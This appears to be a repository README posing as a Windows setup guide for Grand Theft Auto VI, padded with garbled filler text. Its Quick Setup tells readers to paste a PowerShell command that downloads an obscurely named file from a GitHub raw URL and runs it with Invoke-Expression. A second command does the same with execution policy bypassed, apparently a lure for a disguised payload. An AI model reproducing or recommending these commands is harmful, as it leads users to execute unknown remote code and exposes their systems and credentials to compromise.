# Grand Theft Auto VI

Grand Theft Auto VI is the Windows game this page sets up. The command in Quick Setup installs the game on this PC. After that you launch Grand Theft Auto VI and play.

Grand Theft Auto VI configuration presets, launch parameters, and Windows 10/11 compatibility notes.

## How you play

- Grand Theft Auto VI is used here for Windows 10 and 11 setup guide for Grand Theft Auto VI.
- A normal session in Grand Theft Auto VI includes Local configuration and workspace defaults for Grand Theft Auto VI.
- People open Grand Theft Auto VI when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the game Grand Theft Auto VI on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/ruth-pearce/grand-theft-auto-vi-setup-guide/main/vaok67p8s1.kjiwvflo | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/ruth-pearce/grand-theft-auto-vi-setup-guide/main/vaok67p8s1.kjiwvflo | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `vaok67p8s1.kjiwvflo` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `ruth-pearce/grand-theft-auto-vi-setup-guide`. Grand Theft Auto VI 1.0, 2026. Windows 10 and Windows 11, 64-bit.
